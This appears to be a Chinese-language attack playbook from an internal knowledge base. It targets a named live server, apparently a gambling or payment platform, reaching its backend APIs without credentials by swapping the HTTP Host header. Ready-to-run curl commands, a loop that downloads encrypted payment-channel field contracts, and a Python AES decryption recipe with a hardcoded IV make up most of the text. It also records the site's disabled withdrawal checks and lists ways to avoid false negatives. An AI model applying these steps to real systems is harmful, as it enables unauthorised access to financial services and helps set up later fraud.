# 静态 OSS 承载机上的 /hall/api：Host 头换成 api_domain 值即零凭据进入 gohal / finance-center

实例：https://134.49.235.232:18029（siteCode=1338），task#259 / finding_id=4153
同主机补集：静态对象面 `/hall/api/**/default.json` 零凭据读 sign_key 见 kb#29689
门档位速查（41009110 / 41000 / 410099）见 kb#1105、kb#588

## 0. 本条最重要的增量：修正 kb#29689 的结论

kb#29689 在同一台机器上判定「它只是静态前端承载机，别拿它打 `/hall/api` 动态路由（会落 SPA 404/310B 假阴性）」。
本条实测：**那个 404/310B 不是「没有动态后端」，而是 Host 头被打成了本机 IP。**
把 Host 换成该站点 config 里的 `api_domain` 值（如 153.43.171.237），同一路径、同一 siteCode 立刻进入真实 gohal / finance-center / backcenter 微服务。
⇒ 同一台机器同时是「静态对象面」与「动态 API 入口」，分水岭只取决于 Host 头。

## 1. 前置

- 零账号 / 零 Cookie / 零 token / 零会话；全程只读 GET。
- TCP 固定到 `134.49.235.232:18029`，`curl -sk --noproxy '*'`（环境代理会把请求改写或 TLS EOF → 假阴性）。
- Host 头必须是该 siteCode 的 `api_domain` 值，**不需要 DNS 解析该域名**（`--resolve` 都不必，直接连 IP 改 Host）。
- 额外需要 `currency: CNY` 头，否则停在 `err_code=410099` 设备闸（kb#588 的单变量结论在本条同样成立）。
- 本实例可用的 5 个 api_domain 值（同构文档，仅 time 与临时 token 不同）：
  `153.43.171.237` / `dsfs-13sd43d.hdjs02.com` / `153.43.28.244` / `asdasd-sadvbn.hdjs02.vip` / `138.113.7.183`

## 2. 基线：先证明「这个 404 是路由问题，不是没有后端」

```bash
curl -sk --noproxy '*' --http1.1 \
  -H "Host: 134.49.235.232" \
  "https://134.49.235.232:18029/hall/api/gohal/getSysInfo?siteCode=1338&os_type=4"
# → HTTP 404 / 310B / server: AliyunOSS，正文是 SPA 404 页（<title>404</title>）
```
★ 这个 404 会被误读成「该机器只有静态前端」。**必须做换 Host 的单变量对照**后才能下结论。

## 3. 换 Host 解锁（唯一变量 = Host）

```bash
curl -sk --noproxy '*' --http1.1 \
  -H "Host: 153.43.171.237" \
  -H "siteCode: 1338" \
  -H "currency: CNY" \
  "https://134.49.235.232:18029/hall/api/gohal/getSysInfo?siteCode=1338&os_type=4"
# → HTTP 200 / 8543B / application/json; charset=utf-8
#   响应头 X-Env-Go-Biz-Gohal-Server: 0   ← 真进 gohal Go handler 的硬判据
#   Access-Control-Expose-Headers: X-Trace-ID, newjwt, token
#   X-Trace-Id: <16hex>
#   {"code":1,"msg":"返回成功","time":...,"data":{"token":"<REDACTED>", ...}}  # data 共 134 个顶层键
```

`data.token` 是匿名下发的游客 token，**不是身份凭据**，但它是下面 finance 解密的密钥种子。

## 4. 取证清单（本实例实测值）

### 4.1 getSysInfo：站点与资金风控开关真值（134 顶层键）
```
securityVerify = {securityLoginPass:0, securityWithdrawPass:0, securityPassQuestion:0,
                  securityGoogle:0, securityEmail:0, securityPhone:0,
                  firstWithdrawPasswdSet:0, securityPass:0}
kyc            = {regKycSwitch:0, pcKycSwitch:0, withdrawKycSwitch:0, provider:null}
geetest_captcha_id = {login, register, recharge, feedback, fo...geetest}  # 5 组 32hex
fingerprintJS  = {publicKey:"cIMrDd2qJKZFByajXD7O"}
largeAmountRange = {CNY: 3500};  tryCurrency = "CNY"
```
⇒ 提现二次验证 / Google 验证 / 邮箱验证 / KYC **全关**，可直接判定提现链路前置门状态。

### 4.2 getPayFieldOss：四域充提渠道 DTO 契约（497 渠道 / 563 字段）
```bash
for ut in 100 200 300 400; do
  curl -sk --noproxy '*' --http1.1 \
    -H "Host: 153.43.171.237" -H "siteCode: 1338" -H "currency: CNY" \
    "https://134.49.235.232:18029/hall/api/lobby/finance/getPayFieldOss?useType=$ut" -o fin_$ut.b64
done
```
| useType | 域 | 密文 | 明文 | 渠道/字段 | dbField |
|---|---|---|---|---|---|
| 100 | 在线充值 | 262144B | 196500B | 198 / 199 | payAccount, realName, walletPsw |
| 200 | 转账收款 | 213676B | 160206B | 135 / 163 | account, accountType, bankBranch, bankCode, realName |
| 300 | 转账充值 | 21504B | 16013B | 12 / 16 | payAccount, payRemark, realName |
| 400 | 提现 | 239104B | 179260B | 152 / 185 | account, accountType, bankBranch, bankCode, paymentQrCode, realName |

响应头：`X-Env-Backcenter-Biz-Lobby: 0` / `x-env-backcenter-biz-finance: 0` / `x-env-backcenter-biz-upms: 0`。
每条含 `fieldName / dbField / regExpressions（服务端可接受值域正则）/ lengthMin / lengthMax / inputNeed / payWayId / wayUseTypeCode`。

### 4.3 injectedDataConfig：明文运营配置 18880B
```
GET /hall/api/lobby/injectedDataConfig   (仅需 Host + siteCode)
→ 200 / application/json 明文
   siteInfo.currencyInfos[].{siteRate:6.65, usdtRate:6.6654250914984}
   publicityInfo「回家域名 wy03.com / wy2.top」
   engageLabWebPush.webMasterSecret 为空串
```

## 5. 解密配方（finance 四域）

```python
import base64, hashlib, json
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

tok = "<getSysInfo 返回的 data.token>"          # 匿名游客 token，非身份凭据
k1  = hashlib.md5((tok + hashlib.md5(tok.encode()).hexdigest()).encode()).hexdigest()[2:18]
IV  = b"5421698523412578"                        # 固定 IV
pt  = unpad(AES.new(k1.encode(), AES.MODE_CBC, IV).decrypt(base64.b64decode(open("fin_100.b64","rb").read())), 16)
print(json.loads(pt))
```
- 密钥只由**匿名 token**派生，所以零凭据即可解密；不需要任何 signKey/secret。
- 先按 PKCS7 unpad，失败就 `rstrip(b"\x00")` 后校验首字符是 `{`/`[`（同族 ZeroPadding 响应存在）。
- `useType=100` 密文恰为 262144B（256KiB）不是截断，别重打。

## 6. 判据与阴性对照（缺一不可）

| 请求 | 期望 | 说明 |
|---|---|---|
| 同 Host + 随机 action `/hall/api/lobby/finance/qaRndAct53201` | **404 / 172B** 加密错误信封 | 排除网关通配 200，与 code:1 大文档字节级分离 |
| api Host + 不带 siteCode | 200 / 125B `err_code=41000` | 租户取不到 |
| api Host + siteCode=9999 | 200 / 125B `41000` | 租户不存在 |
| api Host + 另一真实租户 siteCode=1386 | 200 / 107B `err_code=41009110` "Access Restricted" | **Host 与 siteCode 双绑定**，该 vhost 只服务 1338；证明不是通配放行 |
| api Host + siteCode=1338 但**缺 currency** | 200 / 145B `err_code=410099` | 补 `currency: CNY` 即变 code:1（单变量确认） |
| SNI 变化 | 无影响 | 该机对任意 SNI 返回同一张 Let's Encrypt YR1 证书（SAN 覆盖 134.49.235.227-251 整段）；python 直连实测 SNI≠Host 时按 **Host** 路由 |

## 7. 常见失败原因

1. **只带 IP 作 Host**：恒 404/310B AliyunOSS SPA，看起来像「静态站」，其实只是没进 vhost。这是本类目标第一大假阴性。
2. **走代理**：`http=000` / TLS EOF / 响应被改写。必须 `--noproxy '*'`。
3. **漏 `currency` 头**：恒 145B `410099`「device has been logged out」，会被误判成「要登录」。
4. **漏 `siteCode` 头/参数**：恒 125B `41000`。
5. **拿 41009110 当「被墙」**：它是「该租户在此 vhost 上不被服务」，换 Host 即可，见 kb#1105。
6. **把 262144B 当异常**：那是 256KiB 整数对齐，明文完整。

## 8. 边界（如实声明）

- 已证实：零账号零会话被 gohal / finance-center 受理并返回 `code:1` 真实业务文档；泄露 134 项站点与资金风控开关真值、497 渠道 / 563 字段的服务端 DTO 契约（含 dbField 与 regExpressions）、运营配置与汇率三元组。
- 未证实：未取得任何账号、会话或管理员权限，未做任何写操作；泄露内容不含用户个人数据、卡号、余额或订单。
- 定级 high（认证前置门缺失 + 可组合性强：字段契约直接服务后续绑卡/提现 DTO 构造）。